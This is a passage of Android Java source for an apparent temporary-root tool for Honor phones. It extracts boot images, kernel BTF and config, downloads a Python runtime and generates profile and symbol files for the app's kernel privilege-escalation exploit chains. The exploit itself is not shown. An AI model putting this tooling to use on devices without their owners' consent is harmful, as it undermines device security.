    private void addCardButtonPair(LinearLayout parent, final Dialog[] holder,
                                   String leftLabel, final Runnable leftAction,
                                   String rightLabel, final Runnable rightAction) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        Button left = makeButton(leftLabel, C_BTN, C_TEXT);
        Button right = makeButton(rightLabel, C_ACCENT, C_ACCENT_FG);
        left.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
                if (leftAction != null) leftAction.run();
            }
        });
        right.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
                if (rightAction != null) rightAction.run();
            }
        });
        LinearLayout.LayoutParams lp1 = new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lp1.rightMargin = dp(4);
        row.addView(left, lp1);
        LinearLayout.LayoutParams lp2 = new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lp2.leftMargin = dp(4);
        row.addView(right, lp2);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(12);
        parent.addView(row, lp);
    }

    private boolean hasLocalAdaptFiles() {
        return generatedAdaptKernel.equals(currentKernel())
                && generatedAdaptDir != null && !generatedAdaptDir.isEmpty();
    }

    private boolean isTempRootActive() {
        if (Shell.ready()) {
            String id = Shell.exec("su -c id 2>&1");
            if (id.contains("uid=0")) return true;
        }
        // Root may still be active while Shizuku/wireless-debugging is not
        // connected, e.g. right after SukiSU grants temporary root.
        return directSuRoot();
    }

    private boolean isKsuModuleLoaded() {
        if (rootModuleLoadedNow()) return true;
        if (Shell.ready()) {
            String modules = Shell.exec("grep -E '^(kernelsu|sukisu|ksu|apatch|magisk) '"
                    + " /proc/modules 2>/dev/null");
            return modules.contains("kernelsu") || modules.contains("sukisu")
                    || modules.contains("apatch") || modules.contains("magisk")
                    || modules.contains("ksu ");
        }
        return false;
    }

    private void openManagerAndShowAlreadyRoot() {
        if (selectedManager >= 0 && selectedManager < managers.size()) {
            final ManagerInfo m = managers.get(selectedManager);
            showRootResultCard(true, m.pkg, m.name);
            ui.postDelayed(new Runnable() {
                public void run() {
                    openManager(m.pkg);
                }
            }, 2000L);
        } else {
            showRootResultCard(true, null, null);
        }
    }

    private void showExistingAdaptDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int cp = dp(16);
        content.setPadding(cp, dp(4), cp, dp(8));
        final boolean rooted = isTempRootActive();
        String managerName = tr("未检测到", "Not detected");
        if (selectedManager >= 0 && selectedManager < managers.size()
                && managers.get(selectedManager).installed) {
            managerName = managers.get(selectedManager).name;
        }
        LinearLayout status = new LinearLayout(this);
        status.setOrientation(LinearLayout.VERTICAL);
        status.setBackground(rounded(C_ROW, C_STROKE, 14));
        status.setPadding(dp(12), dp(10), dp(12), dp(10));
        addPair(status, tr("临时 root", "Temporary root"),
                rooted ? tr("已生效（本次开机）", "Active (this boot)")
                        : tr("未激活", "Not active"),
                rooted ? C_ACCENT : C_MUTED);
        addPair(status, tr("管理器", "Manager"), managerName, C_TEXT);
        content.addView(status, dialogButtonParams());
        addPathBlock(content, tr("适配目录", "Adapt directory"), generatedAdaptDir);
        boolean isGt143204 = isHonor90Gt143204Kernel();
        if (isGt143204) {
            String slotLabel = currentBootSlotLabel();
            if (slotLabel.isEmpty()) slotLabel = "B";
            String suffix = "_" + slotLabel.toLowerCase();
            addFileRow(content, "boot" + suffix + ".img",
                    tr("当前槽位 boot 镜像", "current slot boot image"));
            addFileRow(content, "init_boot" + suffix + ".img",
                    tr("当前槽位 init_boot 镜像", "current slot init_boot image"));
            addFileRow(content, "vendor_boot" + suffix + ".img",
                    tr("当前槽位 vendor_boot 镜像", "current slot vendor_boot image"));
            addFileRow(content, "vmlinux.btf", tr("当前内核 BTF", "current kernel BTF"));
            addFileRow(content, "kernel-config.gz",
                    tr("当前内核配置", "current kernel config"));
            addFileRow(content, "adapt-info.json",
                    tr("设备、内核与 SHA-256", "device, kernel and SHA-256"));
            addFileRow(content, "README.txt", tr("文件说明", "file description"));
            addCallout(content, tr(
                    "荣耀 90 GT 的 5.15.194 使用内置 CVE-2026-143204 PGS 链，"
                            + "不需要 profile.json / ko-syms.txt；本机镜像与 BTF/config 已存在，"
                            + "可直接开始提权。",
                    "Honor 90 GT 5.15.194 uses the built-in CVE-2026-143204 PGS chain "
                            + "and does not need profile.json / ko-syms.txt. The local images "
                            + "and BTF/config exist; you can root now."),
                    C_MUTED);
        } else {
            addFileRow(content, "profile.json", tr("本机 profile", "local profile"));
            addFileRow(content, "ko-syms.txt", tr("本机 KernelSU 符号表", "local KernelSU symbol table"));
            addCallout(content, tr(
                    "未 root 时启动 99491 提权；已 root 时直接打开 root 管理器。",
                    "Root now checks the current boot: if not rooted it starts the 99491 chain; "
                            + "if already rooted it opens the root manager directly."),
                    C_MUTED);
        }
        Button action = makeButton(rooted
                        ? tr("打开 root 管理器", "Open root manager")
                        : tr("开始提权", "Root now"),
                C_BTN, C_TEXT);
        action.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) {
                    try { holder[0].dismiss(); } catch (Throwable ignored) {}
                }
                if (rooted) openSelectedRootManager(); else run();
            }
        });
        content.addView(action, dialogButtonParams());
        Button reAdapt = makeButton(tr("重新适配 / 选择本地 boot.img",
                        "Re-adapt / choose local boot.img"), C_BTN, C_TEXT);
        reAdapt.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) {
                    try { holder[0].dismiss(); } catch (Throwable ignored) {}
                }
                showAdaptDialogForce();
            }
        });
        content.addView(reAdapt, dialogButtonParams());
        addDeviceFilesButton(content, holder);
        showCardDialog("SELF-ADAPT", tr("本机适配文件已存在", "Local adaptation files found"),
                tr("当前启动：", "Current boot: ") + currentKernel(),
                content, "", tr("关闭", "Close"), holder, null, 0.56f);
    }

    private void openSelectedRootManager() {
        if (selectedManager >= 0 && selectedManager < managers.size()
                && managers.get(selectedManager).installed) {
            openManager(managers.get(selectedManager).pkg);
        } else {
            showMessageCard("MANAGER", tr("未检测到 root 管理器", "No root manager detected"),
                    tr("请先安装并选择一个 root 管理器，然后重新打开本 APP。",
                            "Install and select a root manager first, then reopen this app."));
        }
    }

    private void showAdaptDialog() {
        if (hasLocalAdaptFiles()) {
            showExistingAdaptDialog();
            return;
        }
        showAdaptDialogForce();
    }

    private void showAdaptDialogForce() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int cp = dp(16);
        content.setPadding(cp, dp(4), cp, dp(8));
        addDeviceFilesButton(content, holder);
        if (!Shell.ready()) {
            addCallout(content, tr(
                    "请先连接 Shizuku 或无线调试，再尝试提取当前 boot / init_boot / vendor_boot 镜像。",
                    "Connect Shizuku or wireless debugging before extracting boot, init_boot, "
                            + "and vendor_boot images."),
                    C_WARN);
            showCardDialog("SELF-ADAPT", tr("适配手机", "Self-adapt"),
                    tr("需要先连接运行通道", "Connect a shell channel first"),
                    content, "", tr("关闭", "Close"), holder, null, 0.50f);
            return;
        }
        addPathBlock(content, tr("输出目录", "Output directory"),
                "/sdcard/Download/DSH-Go/自助适配/" + Build.MODEL
                        + "/" + currentKernel());
        addStepRow(content, "1", tr("读取当前槽位", "Read current slot"),
                tr("读取三个分区，并收集 BTF 与内核配置",
                        "Read the three partitions and collect BTF and kernel config"));
        addStepRow(content, "2", tr("生成适配信息", "Create adapt info"),
                tr("adapt-info.json、profile.json 与 ko-syms.txt",
                        "adapt-info.json, profile.json, and ko-syms.txt"));
        addStepRow(content, "3", tr("保存适配资料", "Save adaptation data"),
                tr("下载适配环境后生成临时 root 适配资料",
                        "Download the adaptation runtime and generate temporary-root data"));
        Button localBoot = makeButton(tr("选择本地 boot.img", "Choose local boot.img"),
                C_BTN, C_TEXT);
        localBoot.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) {
                    try { holder[0].dismiss(); } catch (Throwable ignored) {}
                }
                pickLocalBootImage();
            }
        });
        content.addView(localBoot, dialogButtonParams());
        addCallout(content, tr(
                "未 root 或读取分区失败时，可以选择当前设备对应的本地 boot.img；"
                        + "BTF 和内核配置会从当前设备读取。boot.img 必须与当前系统/内核匹配。",
                "If the device is not rooted or partition reads fail, choose the matching local "
                        + "boot.img for this device; BTF and kernel config are read from the "
                        + "current device. The boot.img must match the current system/kernel."),
                C_MUTED);
        addCallout(content, tr(
                "Shizuku 只有 shell 权限；未完成临时 root 时，读取 boot、init_boot、vendor_boot 分区可能失败。",
                "Shizuku has shell-only privileges; reading boot, init_boot, or vendor_boot "
                        + "may fail without temporary root."),
                C_WARN);
        addCallout(content, tr(
                "首次生成 profile/syms 会下载约 26 MB 的 Android Python 适配环境（只下载一次）；之后直接复用。",
                "The first profile/syms generation downloads the Android Python adaptation "
                        + "runtime (about 26 MB) once and reuses it afterward."),
                C_MUTED);
        showCardDialog("SELF-ADAPT", tr("适配手机", "Self-adapt"),
                tr("提取当前槽位镜像并生成 profile / ko-syms",
                        "Read the current slot images and generate profile / ko-syms"),
                content, tr("需要临时 root 才能读取三个分区",
                        "Reading the three partitions may require temporary root"),
                tr("开始提取", "Start"), holder,
                new Runnable() {
                    public void run() {
                        startSelfAdapt();
                    }
                }, 0.62f);
    }

    private void addDeviceFilesButton(LinearLayout content, final Dialog[] holder) {
        if (!hasAapAn00Files() && !hasHonor90GtFiles()) return;
        Button files = makeButton(tr("本机镜像文件", "Device image files"),
                C_BTN, C_TEXT);
        files.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) {
                    try { holder[0].dismiss(); } catch (Throwable ignored) {}
                }
                showDeviceFilesDialog();
            }
        });
        content.addView(files, dialogButtonParams());
    }

    private void updateAdaptProgress(final TextView view, final String text) {
        if (view == null) return;
        ui.post(new Runnable() {
            public void run() {
                view.setText(text);
            }
        });
    }

    private LinearLayout makeAdaptProgressBar() {
        adaptProgressBox = new LinearLayout(this);
        adaptProgressBox.setOrientation(LinearLayout.HORIZONTAL);
        adaptProgressBox.setGravity(Gravity.CENTER_VERTICAL);
        adaptProgressBox.setVisibility(View.GONE);
        adaptProgressBar = new ProgressBar(this, null,
                android.R.attr.progressBarStyleHorizontal);
        adaptProgressBar.setMax(100);
        adaptProgressBar.setProgress(0);
        adaptProgressBar.setProgressTintList(ColorStateList.valueOf(C_ACCENT));
        adaptProgressBar.setProgressBackgroundTintList(ColorStateList.valueOf(C_ROW));
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(0, dp(8), 1f);
        adaptProgressBox.addView(adaptProgressBar, blp);
        adaptProgressPercent = new TextView(this);
        adaptProgressPercent.setText("0/100%");
        adaptProgressPercent.setTextColor(C_ACCENT);
        adaptProgressPercent.setTextSize(10);
        adaptProgressPercent.setPadding(dp(10), 0, 0, 0);
        adaptProgressBox.addView(adaptProgressPercent);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(8);
        adaptProgressBox.setLayoutParams(lp);
        return adaptProgressBox;
    }

    private void setAdaptProgressPercent(final int percent) {
        final int p = Math.max(0, Math.min(100, percent));
        ui.post(new Runnable() {
            public void run() {
                if (adaptProgressBox != null) adaptProgressBox.setVisibility(View.VISIBLE);
                if (adaptProgressBar != null) adaptProgressBar.setProgress(p);
                if (adaptProgressPercent != null) adaptProgressPercent.setText(p + "/100%");
            }
        });
    }

    private void pickLocalBootImage() {
        try {
            Intent picker = new Intent(Intent.ACTION_OPEN_DOCUMENT);
            picker.addCategory(Intent.CATEGORY_OPENABLE);
            picker.setType("*/*");
            picker.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
            startActivityForResult(picker, REQ_BOOT_IMG);
        } catch (Throwable t) {
            showMessageCard("FILES", tr("无法打开文件选择器", "Cannot open file picker"),
                    String.valueOf(t));
        }
    }

    private boolean adaptRuntimeInstalled() {
        if (!Shell.ready()) return false;
        String out = Shell.exec("test -x " + ADAPT_RUNTIME_DIR
                + "/usr/bin/python3.14 && test \"$(cat " + ADAPT_RUNTIME_DIR
                + "/.runtime-version 2>/dev/null)\" = \"" + ADAPT_RUNTIME_VERSION
                + "\" && echo __ADAPT_RUNTIME_READY__");
        return out.contains("__ADAPT_RUNTIME_READY__");
    }

    private static String bytesToHex(byte[] bytes) {
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) sb.append(String.format("%02x", b & 0xff));
        return sb.toString();
    }

    private String sha256OfFile(File file) {
        InputStream in = null;
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            in = new BufferedInputStream(new FileInputStream(file));
            byte[] buf = new byte[65536];
            int n;
            while ((n = in.read(buf)) > 0) md.update(buf, 0, n);
            return bytesToHex(md.digest());
        } catch (Throwable t) {
            return "";
        } finally {
            try { if (in != null) in.close(); } catch (Throwable ignored) {}
        }
    }

    private String downloadAdaptRuntimeTar(final File tar, final TextView status) {
        if (tar.isFile() && tar.length() > 0
                && ADAPT_RUNTIME_SHA.equalsIgnoreCase(sha256OfFile(tar))) {
            return null;
        }
        updateAdaptProgress(status, tr("正在下载适配环境（约 26 MB）…",
                "Downloading adaptation runtime (about 26 MB)…"));
        setAdaptProgressPercent(0);
        File part = new File(tar.getParentFile(), tar.getName() + ".part");
        HttpURLConnection conn = null;
        BufferedInputStream in = null;
        FileOutputStream out = null;
        try {
            int code = -1;
            for (String candidate : Sources.releaseAssetCandidates(this,
                    ADAPT_RUNTIME_TAG, ADAPT_RUNTIME_ASSET)) {
                try {
                    conn = (HttpURLConnection) new URL(candidate).openConnection();
                    conn.setInstanceFollowRedirects(true);
                    conn.setConnectTimeout(20000);
                    conn.setReadTimeout(120000);
                    conn.setRequestProperty("User-Agent", "HonorTempRoot/" + appVersionShort());
                    code = conn.getResponseCode();
                    if (code == 200) break;
                    conn.disconnect();
                    conn = null;
                } catch (Throwable ignored) {
                    if (conn != null) conn.disconnect();
                    conn = null;
                }
            }
            if (conn == null || code != 200) return "下载环境失败：HTTP " + code;
            long total = conn.getContentLength();
            if (total <= 0) total = ADAPT_RUNTIME_EXPECTED_BYTES;
            in = new BufferedInputStream(conn.getInputStream());
            out = new FileOutputStream(part);
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] buf = new byte[65536];
            long read = 0;
            long lastReport = 0;
            int n;
            while ((n = in.read(buf)) > 0) {
                out.write(buf, 0, n);
                md.update(buf, 0, n);
                read += n;
                if (read - lastReport >= 256 * 1024) {
                    lastReport = read;
                    int pct = (int) Math.min(100, read * 100 / total);
                    setAdaptProgressPercent(pct);
                    updateAdaptProgress(status, tr("正在下载适配环境（约 26 MB）…",
                            "Downloading adaptation runtime (about 26 MB)…"));
                }
            }
            out.flush();
            out.close();
            out = null;
            in.close();
            in = null;
            String sha = bytesToHex(md.digest());
            if (!ADAPT_RUNTIME_SHA.equalsIgnoreCase(sha)) {
                part.delete();
                return "适配环境 SHA-256 校验失败";
            }
            if (tar.exists()) tar.delete();
            if (!part.renameTo(tar)) {
                part.delete();
                return "适配环境保存失败";
            }
            setAdaptProgressPercent(100);
            return null;
        } catch (Throwable t) {
            part.delete();
            return "下载环境失败：" + t;
        } finally {
            try { if (in != null) in.close(); } catch (Throwable ignored) {}
            try { if (out != null) out.close(); } catch (Throwable ignored) {}
            if (conn != null) conn.disconnect();
        }
    }

    private boolean validBtfFile(String btfPath) {
        return Shell.exec("test -s '" + btfPath + "' && [ $(wc -c < '" + btfPath
                + "') -gt 4096 ] && echo __BTF_OK__").contains("__BTF_OK__");
    }

    private boolean readKernelConfig(String cfgPath) {
        Shell.exec("su -c 'cat /proc/config.gz > \"" + cfgPath + "\"' 2>/dev/null");
        boolean ok = Shell.exec("test -s '" + cfgPath
                + "' && gzip -dc '" + cfgPath + "' >/dev/null 2>&1 && echo __CFG_OK__")
                .contains("__CFG_OK__");
        if (!ok) {
            Shell.exec("cat /proc/config.gz > \"" + cfgPath + "\" 2>/dev/null");
            ok = Shell.exec("test -s '" + cfgPath
                    + "' && gzip -dc '" + cfgPath + "' >/dev/null 2>&1 && echo __CFG_OK__")
                    .contains("__CFG_OK__");
        }
        if (!ok) Shell.exec("rm -f '" + cfgPath + "' 2>/dev/null");
        return ok;
    }

    private boolean readKernelBtf(String btfPath, final TextView status) {
        Shell.exec("su -c 'cat /sys/kernel/btf/vmlinux > \"" + btfPath + "\"' 2>/dev/null");
        boolean ok = validBtfFile(btfPath);
        if (!ok) {
            Shell.exec("cat /sys/kernel/btf/vmlinux > \"" + btfPath + "\" 2>/dev/null");
            ok = validBtfFile(btfPath);
        }
        if (ok) return true;
        Shell.exec("rm -f '" + btfPath + "' 2>/dev/null");
        return fetchDeviceBtf(btfPath, status);
    }

    private boolean fetchDeviceBtf(final String btfPath, final TextView status) {
        boolean is90gt = hasHonor90GtFiles();
        if (!is90gt && !"6.12.81-android16-6-g890797cbdad4-abogki586174351-4k".equals(currentKernel())) {
            return false;
        }
        String[][] files = is90gt ? DEVICE_IMAGE_FILES_90GT : DEVICE_IMAGE_FILES;
        String tag = is90gt ? DEVICE_FILES_TAG_90GT : DEVICE_FILES_TAG;
        String sha = "";
        for (String[] f : files) {
            if ("vmlinux.btf".equals(f[0])) sha = f[4];
        }
        updateAdaptProgress(status, tr("正在从 device-resources 下载 vmlinux.btf（约 "
                        + (is90gt ? "6.0 MB" : "6.8 MB") + "）…",
                "Downloading vmlinux.btf from device-resources (about "
                        + (is90gt ? "6.0 MB" : "6.8 MB") + ")…"));
        setAdaptProgressPercent(0);
        File part = new File(btfPath + ".part");
        HttpURLConnection conn = null;
        InputStream in = null;
        FileOutputStream out = null;
        try {
            int code = -1;
            for (String candidate : Sources.releaseAssetCandidates(this,
                    tag, "vmlinux.btf")) {
                try {
                    conn = (HttpURLConnection) new URL(candidate).openConnection();
                    conn.setInstanceFollowRedirects(true);
                    conn.setConnectTimeout(20000);
                    conn.setReadTimeout(120000);
                    conn.setRequestProperty("User-Agent", "HonorTempRoot/" + appVersionShort());
                    code = conn.getResponseCode();
                    if (code == 200) break;
                    conn.disconnect();
                    conn = null;
                } catch (Throwable ignored) {
                    if (conn != null) conn.disconnect();
                    conn = null;
                }
            }
            if (conn == null || code != 200) return false;
            long total = conn.getContentLength();
            if (total <= 0) total = is90gt ? 6253919L : 7131660L;
            in = new BufferedInputStream(conn.getInputStream());
            out = new FileOutputStream(part);
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] buf = new byte[65536];
            long read = 0;
            long lastReport = 0;
            int n;
            while ((n = in.read(buf)) > 0) {
                out.write(buf, 0, n);
                md.update(buf, 0, n);
                read += n;
                if (read - lastReport >= 256 * 1024) {
                    lastReport = read;
                    setAdaptProgressPercent((int) Math.min(100, read * 100 / total));
                }
            }
            out.flush();
            out.close();
            out = null;
            in.close();
            in = null;
            if (!sha.isEmpty() && !sha.equalsIgnoreCase(bytesToHex(md.digest()))) {
                part.delete();
                return false;
            }
            Shell.exec("rm -f '" + btfPath + "' 2>/dev/null");
            if (!part.renameTo(new File(btfPath))) {
                part.delete();
                return false;
            }
            setAdaptProgressPercent(100);
            return true;
        } catch (Throwable t) {
            part.delete();
            return false;
        } finally {
            try { if (in != null) in.close(); } catch (Throwable ignored) {}
            try { if (out != null) out.close(); } catch (Throwable ignored) {}
            if (conn != null) conn.disconnect();
        }
    }

    private String ensureAdaptRuntime(final TextView status) {
        if (adaptRuntimeInstalled()) return null;
        if (!Shell.ready()) return "运行通道未连接";
        File dir = getExternalFilesDir(null);
        if (dir == null) return "无法获取外部文件目录";
        dir = new File(dir, "adapt-runtime");
        if (!dir.exists() && !dir.mkdirs()) return "无法创建环境缓存目录";
        File tar = new File(dir, ADAPT_RUNTIME_ASSET);
        String err = downloadAdaptRuntimeTar(tar, status);
        if (err != null) return err;
        updateAdaptProgress(status, tr("正在解压适配环境…", "Extracting adaptation runtime…"));
        String extract = "rm -rf " + ADAPT_RUNTIME_DIR + " && mkdir -p "
                + ADAPT_RUNTIME_DIR + " && tar -xzf '" + tar.getAbsolutePath()
                + "' -C " + ADAPT_RUNTIME_DIR + " && test -x " + ADAPT_RUNTIME_DIR
                + "/usr/bin/python3.14 && echo __ADAPT_RUNTIME_OK__ 2>&1";
        String out = Shell.exec(extract);
        if (!out.contains("__ADAPT_RUNTIME_OK__")) {
            String su = Shell.exec("su -c '" + extract.replace("'", "'\\''") + "' 2>&1");
            if (!su.contains("__ADAPT_RUNTIME_OK__")) {
                return "解压适配环境失败：" + lastLine(out);
            }
        }
        Shell.exec("echo " + ADAPT_RUNTIME_VERSION + " > " + ADAPT_RUNTIME_DIR
                + "/.runtime-version 2>&1");
        if (!adaptRuntimeInstalled()) return "适配环境安装校验失败";
        return null;
    }

    private String[] generateAdaptFiles(String base, String bootFile, boolean hasBtf,
                                        boolean hasCfg, final TextView status) {
        String[] result = new String[]{"", "", ""};
        if (!hasBtf || !hasCfg) {
            result[2] = "未提取到 vmlinux.btf 或 kernel-config.gz";
            return result;
        }
        if (!Shell.ready()) {
            result[2] = "运行通道未连接";
            return result;
        }
        String err = ensureAdaptRuntime(status);
        if (err != null) {
            result[2] = err;
            return result;
        }
        updateAdaptProgress(status,
                tr("正在重建 vmlinux 并生成 profile / ko-syms（约 1–2 分钟）…",
                        "Rebuilding vmlinux and generating profile / ko-syms (1–2 min)…"));
        String cfgPath = ADAPT_RUNTIME_DIR + "/kernel-config";
        Shell.exec("gzip -dc '" + base + "/kernel-config.gz' > '" + cfgPath
                + "' 2>&1");
        if (!Shell.exec("test -s '" + cfgPath + "' && echo __CFG_OK__")
                .contains("__CFG_OK__")) {
            result[2] = "内核配置解压失败";
            return result;
        }
        Shell.exec("rm -f '" + base + "/profile.json' '" + base + "/ko-syms.txt' 2>/dev/null");
        genProgressStop = false;
        setAdaptProgressPercent(0);
        Thread genProgress = new Thread(new Runnable() {
            public void run() {
                long start = SystemClock.elapsedRealtime();
                int last = -1;
                while (!genProgressStop) {
                    long el = SystemClock.elapsedRealtime() - start;
                    int pct = (int) Math.min(95, el * 95 / 110000L);
                    if (pct != last) {
                        last = pct;
                        setAdaptProgressPercent(pct);
                    }
                    try {
                        Thread.sleep(500);
                    } catch (InterruptedException e) {
                        break;
                    }
                }
            }
        });
        genProgress.start();
        String py = ADAPT_RUNTIME_DIR + "/usr/bin/python3.14";
        String sp = ADAPT_RUNTIME_DIR + "/usr/lib/python3.14/site-packages";
        String cmd = "P=" + ADAPT_RUNTIME_DIR + "/usr;"
                + " export LD_LIBRARY_PATH=$P/lib PYTHONHOME=$P"
                + " PYTHONPATH=$P/lib/python3.14/site-packages;"
                + " " + py + " " + sp + "/run_adapt.py"
                + " --boot '" + base + "/" + bootFile + "'"
                + " --btf '" + base + "/vmlinux.btf'"
                + " --config '" + cfgPath + "'"
                + " --release '" + currentKernel() + "'"
                + " --out '" + base + "' 2>&1";
        String log = Shell.exec(cmd);
        genProgressStop = true;
        append(tail(log, 3000));
        if (!Shell.exec("test -s '" + base + "/profile.json' && echo __PROFILE_OK__")
                .contains("__PROFILE_OK__")) {
            result[2] = "profile.json 生成失败：" + lastLine(log);
            return result;
        }
        if (!Shell.exec("test -s '" + base + "/ko-syms.txt' && echo __SYMS_OK__")
                .contains("__SYMS_OK__")) {
            result[2] = "ko-syms.txt 生成失败：" + lastLine(log);
            return result;
        }
        result[0] = base + "/profile.json";
        result[1] = base + "/ko-syms.txt";
        setAdaptProgressPercent(100);
        updateAdaptProgress(status, tr("适配资料生成完成",
                "Adaptation files generated"));
        return result;
    }

    private static String tail(String text, int max) {
        if (text == null) return "";
        return text.length() <= max ? text : text.substring(text.length() - max);
    }

    private static String lastLine(String text) {
        if (text == null) return "";
        String[] lines = text.trim().split("\\r?\\n");
        for (int i = lines.length - 1; i >= 0; i--) {
            String line = lines[i].trim();
            if (line.isEmpty() || line.startsWith("__EXIT__")) continue;
            return line;
        }
        return "";
    }

    private void startSelfAdaptFromLocalBoot(final Uri uri) {
        append("\n--- " + tr("本地 boot.img 适配", "Local boot.img adaptation") + " ---\n");
        setStatus("状态：正在读取本地 boot.img…", "#D8B36C");
        final Dialog[] progress = new Dialog[1];
        LinearLayout progressContent = new LinearLayout(this);
        progressContent.setOrientation(LinearLayout.VERTICAL);
        int cp = dp(16);
        progressContent.setPadding(cp, dp(4), cp, dp(8));
        addCallout(progressContent, tr(
                "正在读取本地 boot.img，并收集当前设备的 BTF/内核配置，随后生成 profile 与 ko-syms。",
                "Reading the local boot.img and current device BTF/kernel config, then "
                        + "generating profile and ko-syms."), C_MUTED);
        progressContent.addView(makeAdaptProgressBar());
        final TextView progressStatus = new TextView(this);
        progressStatus.setText(tr("准备复制 boot.img…", "Preparing to copy boot.img…"));
        progressStatus.setTextColor(C_ACCENT);
        progressStatus.setTextSize(11);
        progressStatus.setLineSpacing(0f, 1.2f);
        progressStatus.setPadding(0, dp(8), 0, 0);
        progressContent.addView(progressStatus);
        showCardDialog("SELF-ADAPT", tr("本地 boot.img 适配", "Local boot.img adaptation"),
                tr("从本地文件生成 profile / ko-syms", "Generate profile / ko-syms from a local file"),
                progressContent, "", null, progress, null, 0.60f);
        ui.postDelayed(new Runnable() {
            public void run() {
                new Thread(new Runnable() {
                    public void run() {
                        final String base = "/sdcard/Download/DSH-Go/自助适配/"
                                + Build.MODEL + "/" + currentKernel();
                        String bootName = "boot_import.img";
                        boolean bootOk = false;
                        boolean hasBtf = false;
                        boolean hasCfg = false;
                        String bootHash = "";
                        String btfHash = "";
                        String cfgHash = "";
                        String[] gen = {"", "", ""};
                        String error = "";
                        try {
                            File dir = getExternalFilesDir(null);
                            if (dir == null) throw new IllegalStateException("无法获取外部文件目录");
                            File tmp = new File(dir, "import-boot.img");
                            updateAdaptProgress(progressStatus,
                                    tr("正在复制本地 boot.img…", "Copying local boot.img…"));
                            InputStream in = null;
                            FileOutputStream out = null;
                            try {
                                in = getContentResolver().openInputStream(uri);
                                if (in == null) throw new IllegalStateException("无法读取所选文件");
                                out = new FileOutputStream(tmp);
                                byte[] buf = new byte[65536];
                                int n;
                                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
                            } finally {
                                try { if (in != null) in.close(); } catch (Throwable ignored) {}
                                try { if (out != null) out.close(); } catch (Throwable ignored) {}
                            }
                            Shell.exec("mkdir -p '" + base + "'");
                            String cpOut = Shell.exec("cp '" + tmp.getAbsolutePath()
                                    + "' '" + base + "/" + bootName
                                    + "' && test -s '" + base + "/" + bootName
                                    + "' && echo __BOOT_IMPORT_OK__");
                            if (!cpOut.contains("__BOOT_IMPORT_OK__")) {
                                throw new IllegalStateException("复制 boot.img 到适配目录失败");
                            }
                            bootOk = true;
                            String hashLine = firstLine(Shell.exec(
                                    "sha256sum '" + base + "/" + bootName + "' 2>/dev/null"));
                            bootHash = hashLine.length() > 64
                                    ? hashLine.substring(0, 64) : hashLine;
                            updateAdaptProgress(progressStatus,
                                    tr("正在收集 vmlinux.btf 与内核配置…",
                                            "Collecting vmlinux.btf and kernel config…"));
                            String btfPath = base + "/vmlinux.btf";
                            String cfgPath = base + "/kernel-config.gz";
                            boolean btfOk = readKernelBtf(btfPath, progressStatus);
                            if (btfOk) {
                                String line = firstLine(Shell.exec("sha256sum '" + btfPath
                                        + "' 2>/dev/null"));
                                btfHash = line.length() > 64 ? line.substring(0, 64) : line;
                            }
                            boolean cfgOk = readKernelConfig(cfgPath);
                            if (cfgOk) {
                                String line = firstLine(Shell.exec("sha256sum '" + cfgPath
                                        + "' 2>/dev/null"));
                                cfgHash = line.length() > 64 ? line.substring(0, 64) : line;
                            }
                            hasBtf = btfOk;
                            hasCfg = cfgOk;
                            if (hasBtf && hasCfg) {
                                gen = generateAdaptFiles(base, bootName, hasBtf, hasCfg,
                                        progressStatus);
                            } else {
                                gen[2] = "未读取到 vmlinux.btf 或 kernel-config.gz";
                            }
                            String info = "{\n"
                                    + "  \"model\": \"" + Build.MODEL + "\",\n"
                                    + "  \"device\": \"" + deviceName() + "\",\n"
                                    + "  \"kernel\": \"" + currentKernel() + "\",\n"
                                    + "  \"source\": \"local_boot_img\",\n"
                                    + "  \"boot_image\": \"" + bootName + "\",\n"
                                    + "  \"boot_sha256\": \"" + bootHash + "\",\n"
                                    + "  \"btf_image\": \"" + (hasBtf ? "vmlinux.btf" : "") + "\",\n"
                                    + "  \"btf_sha256\": \"" + (hasBtf ? btfHash : "") + "\",\n"
                                    + "  \"kernel_config_image\": \"" + (hasCfg ? "kernel-config.gz" : "") + "\",\n"
                                    + "  \"kernel_config_sha256\": \"" + (hasCfg ? cfgHash : "") + "\",\n"
                                    + "  \"generated_profile\": " + (!gen[0].isEmpty()) + ",\n"
                                    + "  \"generated_syms\": " + (!gen[1].isEmpty()) + "\n"
                                    + "}\n";
                            writeShellFile(base + "/adapt-info.json", info);
                            String readme = tr(
                                    "本地 boot.img 适配资料：\n\n"
                                            + bootName + "：用户提供的 boot.img。\n"
                                            + (hasBtf ? "vmlinux.btf：从当前设备读取的 BTF。\n" : "")
                                            + (hasCfg ? "kernel-config.gz：从当前设备读取的内核配置。\n" : "")
                                            + (gen[0].isEmpty()
                                                    ? "未生成 profile/ko-syms：" + gen[2] + "\n"
                                                    : "profile.json / ko-syms.txt：本次生成的临时 root 适配资料。\n")
